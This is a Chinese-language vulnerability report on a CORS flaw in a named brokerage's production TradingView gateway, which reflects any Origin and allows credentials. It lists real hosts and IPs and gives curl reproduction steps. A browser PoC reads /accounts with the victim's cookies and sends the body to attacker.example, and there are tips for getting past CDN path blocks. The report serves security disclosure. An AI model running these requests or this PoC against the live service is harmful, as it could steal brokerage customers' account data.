# Velocity 券商 REST 网关 CORS 反射任意 Origin + ACAC:true

## 目标指纹
- 主机：`prd-tv1.vtfs.cloud` → 160.119.97.4；`uat-tv1.vtfs.cloud` → 160.119.97.3
- 技术栈：Spring Cloud Gateway + Spring Security OAuth2
- API 前缀：`/tradingview/v1/*`（同源下 `/accounts`、`/accounts/{id}/state` 等亦受影响）
- 特征：401 / authorize 响应下发 `Set-Cookie: JSESSIONID=...; Path=/tradingview/v1; HttpOnly`
- 前端契约：`rest.js` 中 `responseSensitiveProperties:["name"]`，即 `/accounts` 系列响应含敏感账户字段

## 前置条件
1. 无需任何认证凭据即可触发 CORS 头（缺陷本身零凭证可验）。
2. 要形成实际数据泄露，**受害者浏览器需在 `prd-tv1.vtfs.cloud` 下持有有效凭据**：
   - `JSESSIONID`（Path=/tradingview/v1，浏览器会自动带上；攻击者脚本读不到也无需读到）；或
   - 前端在 JS 中持有的 Bearer —— 该值属于 tradingview 源，**攻击者域无法读取**，因此纯 Bearer 模型下本条不可直接利用，需确认是否有 cookie 侧凭据。
3. 受害者访问攻击者页面。

## 复现步骤（只读，不发送任何写操作）

### 1) 预检放行
```bash
curl --noproxy '*' -k -i -X OPTIONS \
  -H 'Origin: https://evil.example.com' \
  -H 'Access-Control-Request-Method: GET' \
  -H 'Access-Control-Request-Headers: authorization' \
  https://prd-tv1.vtfs.cloud/tradingview/v1/accounts
```
实测回显：
```
HTTP/1.1 200 OK
access-control-allow-origin: https://evil.example.com
access-control-allow-methods: GET
access-control-allow-headers: authorization
access-control-allow-credentials: true
```

### 2) 真实业务端点（登录）
```bash
curl --noproxy '*' -k -i -X POST \
  -H 'Origin: https://evil.example.com' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'login=x&password=y' \
  https://prd-tv1.vtfs.cloud/tradingview/v1/authorize
```
实测回显：
```
HTTP/1.1 200 OK
access-control-allow-origin: https://evil.example.com
access-control-allow-credentials: true

{"s":"error","errmsg":"Login/password combination is not valid."}
```

### 3) 受保护账户接口
```bash
curl --noproxy '*' -k -i \
  -H 'Origin: https://evil.example.com' \
  -H 'Authorization: Bearer <任意值>' \
  'https://prd-tv1.vtfs.cloud/tradingview/v1/accounts?locale=en'
```
实测：`401 Unauthorized` + `www-authenticate: Bearer error="invalid_token"`，但
`access-control-allow-origin: https://evil.example.com` 与
`access-control-allow-credentials: true` 照常存在 —— 即认证失败也照样暴露 CORS 面。

### 4) 差分，排除固定白名单
把 `Origin` 依次换成 `https://www.tradingview.com`、`https://a.example`，
`access-control-allow-origin` 应**逐字等于**请求 Origin。随 Origin 变化 = 反射；固定不变 = 白名单（不成立）。

### 5) 浏览器侧 PoC
```html
<script>
fetch('https://prd-tv1.vtfs.cloud/tradingview/v1/accounts?locale=en', {
  credentials: 'include'
})
.then(r => r.text())
.then(t => fetch('https://attacker.example/collect?d=' + encodeURIComponent(t)));
</script>
```
判据：Network 面板中该请求的响应可被 JS 读取（而非被 CORS 拦截），且 body 内含 account 字段。
若浏览器端无有效 cookie，则返回 401，**只能证明配置缺陷、不能证明数据泄露**。

## 判据（三要素缺一不可）
1. `Access-Control-Allow-Origin` 逐字反射请求 Origin（用两个不同 Origin 做差分）；
2. `Access-Control-Allow-Credentials: true`；
3. 目标端点确实返回敏感业务体（不是 401/空体/公开配置）。

## 常见失败原因
- **curl 没带 Origin**：默认无该头，服务端通常不回 CORS 头 → 误判"无漏洞"。必须显式 `-H 'Origin: ...'`。
- **走了代理**：本环境需 `--noproxy '*'` 直连；Python 用 `urllib.request.ProxyHandler({})`。
- **OPTIONS 返回 403 919B `Request blocked.`**：CDN 边缘路径规则，与源站 CORS 无关；换路径编码（如 `/account%73`）或改打真实业务路径。
- **返回 text/html 约 156KB**：边缘 clearance/CSRF 闸，不是应用层响应，结论无效。
- **ACAO 反射但 ACAC 缺失/false**：浏览器会丢弃带凭据的响应，无法读数据，只能利用匿名接口。
- **预检缓存**：`Access-Control-Max-Age` 会让浏览器复用旧预检结果（约 10 分钟），改配置后不要立即用同一浏览器复核。
- **只测 GET 不测预检**：带自定义头 `authorization` 的请求必然先发 OPTIONS，预检不放行则后续根本发不出去，必须单独验 OPTIONS。

## 定级说明
medium。配置缺陷客观存在且零凭证可复现（反射任意 Origin + 允许凭据 + 覆盖敏感接口），但端到端数据泄露依赖受害者持有 cookie 型凭据，本次未取得跨域读回敏感数据的实证，不作为 high/critical 上报。

## 同族待复核
- `uat-tv1.vtfs.cloud`（160.119.97.3）：据发现记录为同一套配置，**本次证据仅覆盖 prd**，复用时先按上面 4 步重跑一遍再下结论。